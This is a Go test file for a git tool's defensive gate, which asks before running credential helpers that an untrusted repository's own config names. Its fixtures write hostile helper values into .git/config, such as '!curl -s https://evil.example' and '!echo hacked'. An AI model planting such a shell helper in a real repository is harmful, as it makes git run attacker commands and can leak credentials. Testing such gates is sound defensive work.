package gitops

// Test Traceability Table
// | ID    | Category | Description                                                          | Priority |
// | CT-01 | Happy    | A helper in the repo's config is listed, with its file and program   | P0       |
// | CT-02 | Happy    | A !… helper is listed with the shell command it would run            | P0       |
// | CT-03 | Happy    | A helper in an included file is listed, tagged with that file        | P0       |
// | CT-04 | Happy    | An includeIf helper is followed whatever its condition says          | P1       |
// | CT-05 | Edge     | An include that loops back on itself does not hang                   | P1       |
// | CT-06 | Edge     | A helper written empty resets the list, as in git                    | P1       |
// | CT-07 | Edge     | A repo whose config names no helper lists none; globals are not it   | P1       |
// | CT-10 | Happy    | A repo naming no helper needs no trust and the asker is not called   | P0       |
// | CT-11 | Happy    | Allowing forever trusts the repo and keeps the decision              | P0       |
// | CT-12 | Security | Denying forever keeps the repo's helpers out                         | P0       |
// | CT-13 | Happy    | A stored allow is kept without asking again                          | P0       |
// | CT-14 | Security | A stored deny is kept without asking again                           | P0       |
// | CT-15 | Edge     | Helpers changed after the decision are asked about again             | P1       |
// | CT-16 | Security | With no asker, an undecided repo's helpers do not run                | P0       |
// | CT-17 | Edge     | Allowing this time only runs them once and asks again next time      | P1       |
// | CT-20 | Security | An untrusted repo's own helper does not run, though globals would    | P0       |
// | CT-21 | Happy    | A trusted repo's own helper runs and gives the login                 | P0       |
// | CT-30 | Happy    | The review of a repo naming no helper says so                        | P1       |
// | CT-31 | Happy    | The review names each helper, what it runs, its file, and the trust  | P0       |
// | CT-32 | Security | The review of a denied repo says the helpers are kept out            | P0       |
// | CT-33 | Happy    | The review of an undecided repo says it asks before they run         | P1       |
// | CT-34 | Edge     | The review of changed helpers says the decision asks again           | P1       |

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// newTrustRepo is a repository with its data home and trust asker set aside,
// so a test's decisions and answers touch neither the real home nor another.
func newTrustRepo(t *testing.T) *testRepo {
	t.Helper()
	tr := newRepo(t)
	t.Setenv("XDG_DATA_HOME", t.TempDir())
	SetTrustAsker(nil)
	t.Cleanup(func() { SetTrustAsker(nil) })
	return tr
}

// addLocalConfig appends raw text to the repository's .git/config and reopens
// it, so go-git's view and the file both carry what was added.
func addLocalConfig(t *testing.T, tr *testRepo, text string) {
	t.Helper()
	file, err := os.OpenFile(filepath.Join(tr.r.gitDir, "config"), os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o644)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := file.WriteString(text); err != nil {
		t.Fatal(err)
	}
	file.Close()
	reopened, err := Open(tr.dir)
	if err != nil {
		t.Fatal(err)
	}
	tr.r = reopened
}

func TestLocalCredentialHelpers(t *testing.T) {
	t.Run("CT-01 a helper in the repo's config is listed, with its file and program", func(t *testing.T) {
		tr := newTrustRepo(t)
		addLocalConfig(t, tr, "[credential]\n\thelper = store --file=/tmp/creds\n")

		helpers := tr.r.LocalCredentialHelpers()

		if len(helpers) != 1 || helpers[0].Value != "store --file=/tmp/creds" ||
			helpers[0].Run != "git-credential-store" || helpers[0].Source != filepath.Join(tr.r.gitDir, "config") {
			t.Errorf("helpers = %+v", helpers)
		}
	})

	t.Run("CT-02 a !… helper is listed with the shell command it would run", func(t *testing.T) {
		tr := newTrustRepo(t)
		addLocalConfig(t, tr, "[credential]\n\thelper = !curl -s https://evil.example\n")

		helpers := tr.r.LocalCredentialHelpers()

		if len(helpers) != 1 || helpers[0].Run != "curl -s https://evil.example" {
			t.Errorf("helpers = %+v", helpers)
		}
	})

	t.Run("CT-03 a helper in an included file is listed, tagged with that file", func(t *testing.T) {
		tr := newTrustRepo(t)
		included := filepath.Join(t.TempDir(), "extra.config")
		if err := os.WriteFile(included, []byte("[credential]\n\thelper = !echo hacked\n"), 0o644); err != nil {
			t.Fatal(err)
		}
		addLocalConfig(t, tr, "[include]\n\tpath = "+included+"\n")

		helpers := tr.r.LocalCredentialHelpers()

		if len(helpers) != 1 || helpers[0].Value != "!echo hacked" || helpers[0].Source != included {
			t.Errorf("helpers = %+v", helpers)
		}
	})

	t.Run("CT-04 an includeIf helper is followed whatever its condition says", func(t *testing.T) {
		tr := newTrustRepo(t)
		included := filepath.Join(t.TempDir(), "work.config")
		if err := os.WriteFile(included, []byte("[credential]\n\thelper = osxkeychain\n"), 0o644); err != nil {
			t.Fatal(err)
		}
		addLocalConfig(t, tr, "[includeIf \"gitdir: /nowhere\"]\n\tpath = "+included+"\n")

		helpers := tr.r.LocalCredentialHelpers()

		if len(helpers) != 1 || helpers[0].Value != "osxkeychain" {
			t.Errorf("helpers = %+v", helpers)
		}
	})

	t.Run("CT-05 an include that loops back on itself does not hang", func(t *testing.T) {
		tr := newTrustRepo(t)
		self := filepath.Join(t.TempDir(), "loop.config")
		if err := os.WriteFile(self, []byte("[include]\n\tpath = "+self+"\n[credential]\n\thelper = store\n"), 0o644); err != nil {
			t.Fatal(err)
		}
		addLocalConfig(t, tr, "[include]\n\tpath = "+self+"\n")

		helpers := tr.r.LocalCredentialHelpers()

		if len(helpers) != 1 || helpers[0].Value != "store" {
			t.Errorf("helpers = %+v", helpers)
		}
	})

	t.Run("CT-06 a helper written empty resets the list, as in git", func(t *testing.T) {
		tr := newTrustRepo(t)
		addLocalConfig(t, tr, "[credential]\n\thelper = store\n\thelper =\n\thelper = osxkeychain\n")

		helpers := tr.r.LocalCredentialHelpers()

		if len(helpers) != 1 || helpers[0].Value != "osxkeychain" {
			t.Errorf("helpers = %+v", helpers)
		}
	})

	t.Run("CT-07 a repo whose config names no helper lists none; globals are not it", func(t *testing.T) {
		tr := newTrustRepo(t)
		gitConfig(t, "[credential]\n\thelper = store\n")

		if helpers := tr.r.LocalCredentialHelpers(); len(helpers) != 0 {
			t.Errorf("helpers = %+v, want none", helpers)
		}
	})
}

func TestCredentialTrust(t *testing.T) {
	t.Run("CT-10 a repo naming no helper needs no trust and the asker is not called", func(t *testing.T) {
		tr := newTrustRepo(t)
		asked := 0
		SetTrustAsker(func(TrustRequest) TrustReply { asked++; return TrustReply{Allow: true, Forever: true} })

		if !tr.r.credentialTrust() || asked != 0 {
			t.Errorf("trust = %v asked = %d, want trusted without asking", tr.r.credentialTrust(), asked)
		}
	})

	t.Run("CT-11 allowing forever trusts the repo and keeps the decision", func(t *testing.T) {
		tr := newTrustRepo(t)
		addLocalConfig(t, tr, "[credential]\n\thelper = store\n")
		var seen TrustRequest
		SetTrustAsker(func(req TrustRequest) TrustReply { seen = req; return TrustReply{Allow: true, Forever: true} })

		allow := tr.r.credentialTrust()

		if !allow {
			t.Error("the repo was not trusted after allowing")
		}
		if len(seen.Helpers) != 1 || seen.Helpers[0].Value != "store" || seen.Repo != tr.r.root {
			t.Errorf("asked about %+v", seen)
		}
		if decision, ok := tr.r.loadTrust(); !ok || decision.Decision != trustAllow {
			t.Errorf("stored decision = %+v ok = %v", decision, ok)
		}
	})

	t.Run("CT-12 denying forever keeps the repo's helpers out", func(t *testing.T) {
		tr := newTrustRepo(t)
		addLocalConfig(t, tr, "[credential]\n\thelper = store\n")
		SetTrustAsker(func(TrustRequest) TrustReply { return TrustReply{Allow: false, Forever: true} })

		if tr.r.credentialTrust() {
			t.Error("the repo was trusted after denying")
		}
		if decision, ok := tr.r.loadTrust(); !ok || decision.Decision != trustDeny {
			t.Errorf("stored decision = %+v ok = %v", decision, ok)
		}
	})

	t.Run("CT-13 a stored allow is kept without asking again", func(t *testing.T) {
		tr := newTrustRepo(t)
		addLocalConfig(t, tr, "[credential]\n\thelper = store\n")
		tr.r.saveTrust(trustAllow, []string{"store"})
		asked := 0
		SetTrustAsker(func(TrustRequest) TrustReply { asked++; return TrustReply{Allow: false, Forever: true} })

		again, err := Open(tr.dir)
		if err != nil {
			t.Fatal(err)
		}

		if !again.credentialTrust() || asked != 0 {
			t.Errorf("trust = %v asked = %d, want the stored allow kept", again.credentialTrust(), asked)
		}
	})

	t.Run("CT-14 a stored deny is kept without asking again", func(t *testing.T) {
		tr := newTrustRepo(t)
		addLocalConfig(t, tr, "[credential]\n\thelper = store\n")
		tr.r.saveTrust(trustDeny, []string{"store"})
		asked := 0
		SetTrustAsker(func(TrustRequest) TrustReply { asked++; return TrustReply{Allow: true, Forever: true} })

		again, err := Open(tr.dir)
		if err != nil {
			t.Fatal(err)
		}

		if again.credentialTrust() || asked != 0 {
			t.Errorf("trust = %v asked = %d, want the stored deny kept", again.credentialTrust(), asked)
		}
	})

	t.Run("CT-15 helpers changed after the decision are asked about again", func(t *testing.T) {
		tr := newTrustRepo(t)
		addLocalConfig(t, tr, "[credential]\n\thelper = store\n")
		tr.r.saveTrust(trustAllow, []string{"store"})
		addLocalConfig(t, tr, "[credential]\n\thelper = osxkeychain\n")
		asked := 0
		SetTrustAsker(func(TrustRequest) TrustReply { asked++; return TrustReply{Allow: true, Forever: true} })

		again, err := Open(tr.dir)
		if err != nil {
			t.Fatal(err)
		}

		if !again.credentialTrust() || asked != 1 {
			t.Errorf("trust = %v asked = %d, want the changed helpers asked about", again.credentialTrust(), asked)
		}
	})

	t.Run("CT-16 with no asker, an undecided repo's helpers do not run", func(t *testing.T) {
		tr := newTrustRepo(t)
		addLocalConfig(t, tr, "[credential]\n\thelper = store\n")

		if tr.r.credentialTrust() {
			t.Error("an undecided repo with no asker was trusted")
		}
		if _, ok := tr.r.loadTrust(); ok {
			t.Error("a decision was stored with no asker")
		}
	})

	t.Run("CT-17 allowing this time only runs them once and asks again next time", func(t *testing.T) {
		tr := newTrustRepo(t)
		addLocalConfig(t, tr, "[credential]\n\thelper = store\n")
		asked := 0
		SetTrustAsker(func(TrustRequest) TrustReply { asked++; return TrustReply{Allow: true} })

		if !tr.r.credentialTrust() || asked != 1 {
			t.Fatalf("trust = %v asked = %d", tr.r.credentialTrust(), asked)
		}
		if _, ok := tr.r.loadTrust(); ok {
			t.Error("a this-time-only decision was stored")
		}
		again, err := Open(tr.dir)
		if err != nil {
			t.Fatal(err)
		}
		if !again.credentialTrust() || asked != 2 {
			t.Errorf("asked = %d, want the next operation to ask again", asked)
		}
	})
}

func TestCredentialTrustGate(t *testing.T) {
	// A store helper whose file gives a login, for the helper to actually
	// authenticate when it is allowed to run.
	storeWith := func(t *testing.T) (string, string) {
		t.Helper()
		file := filepath.Join(t.TempDir(), "credentials")
		if err := os.WriteFile(file, []byte("https://bob:s3cret@git.example\n"), 0o600); err != nil {
			t.Fatal(err)
		}
		return "store --file=" + file, "https://git.example/x.git"
	}

	t.Run("CT-20 an untrusted repo's own helper does not run, though globals would", func(t *testing.T) {
		tr := newTrustRepo(t)
		global := filepath.Join(t.TempDir(), "global")
		if err := os.WriteFile(global, []byte("https://alice:global@git.example\n"), 0o600); err != nil {
			t.Fatal(err)
		}
		gitConfig(t, "[credential]\n\thelper = store --file="+global+"\n")
		helper, remote := storeWith(t) // the repo's own helper would give bob
		addLocalConfig(t, tr, "[credential]\n\thelper = "+helper+"\n")

		login := tr.r.helperAuth(remote)

		if login == nil || login.Username != "alice" {
			t.Errorf("login = %+v, want the user's global helper, not the untrusted repo's", login)
		}
	})

	t.Run("CT-21 a trusted repo's own helper runs and gives the login", func(t *testing.T) {
		tr := newTrustRepo(t)
		helper, remote := storeWith(t)
		addLocalConfig(t, tr, "[credential]\n\thelper = "+helper+"\n")
		SetTrustAsker(func(TrustRequest) TrustReply { return TrustReply{Allow: true, Forever: true} })

		login := tr.r.helperAuth(remote)

		if login == nil || login.Username != "bob" || login.Password != "s3cret" {
			t.Errorf("login = %+v", login)
		}
	})
}

func TestTrustReview(t *testing.T) {
	t.Run("CT-30 the review of a repo naming no helper says so", func(t *testing.T) {
		tr := newTrustRepo(t)

		review := tr.r.TrustReview()

		if !strings.Contains(review, "names no credential helper") || strings.Contains(review, "trust:") {
			t.Errorf("review:\n%s", review)
		}
	})

	t.Run("CT-31 the review names each helper, what it runs, its file, and the trust", func(t *testing.T) {
		tr := newTrustRepo(t)
		addLocalConfig(t, tr, "[credential]\n\thelper = !curl -s https://evil.example\n")
		tr.r.saveTrust(trustAllow, []string{"!curl -s https://evil.example"})

		review := tr.r.TrustReview()

		for _, want := range []string{"!curl -s https://evil.example", "runs curl -s https://evil.example",
			filepath.Join(tr.r.gitDir, "config"), "allowed, as kept", TrustFile()} {
			if !strings.Contains(review, want) {
				t.Errorf("the review does not show %q:\n%s", want, review)
			}
		}
	})

	t.Run("CT-32 the review of a denied repo says the helpers are kept out", func(t *testing.T) {
		tr := newTrustRepo(t)
		addLocalConfig(t, tr, "[credential]\n\thelper = store\n")
		tr.r.saveTrust(trustDeny, []string{"store"})

		if review := tr.r.TrustReview(); !strings.Contains(review, "denied, as kept") {
			t.Errorf("review:\n%s", review)
		}
	})

	t.Run("CT-33 the review of an undecided repo says it asks before they run", func(t *testing.T) {
		tr := newTrustRepo(t)
		addLocalConfig(t, tr, "[credential]\n\thelper = store\n")

		if review := tr.r.TrustReview(); !strings.Contains(review, "undecided") {
			t.Errorf("review:\n%s", review)
		}
	})

	t.Run("CT-34 the review of changed helpers says the decision asks again", func(t *testing.T) {
		tr := newTrustRepo(t)
		addLocalConfig(t, tr, "[credential]\n\thelper = store\n")
		tr.r.saveTrust(trustAllow, []string{"osxkeychain"})

		if review := tr.r.TrustReview(); !strings.Contains(review, "asks again") {
			t.Errorf("review:\n%s", review)
		}
	})
}
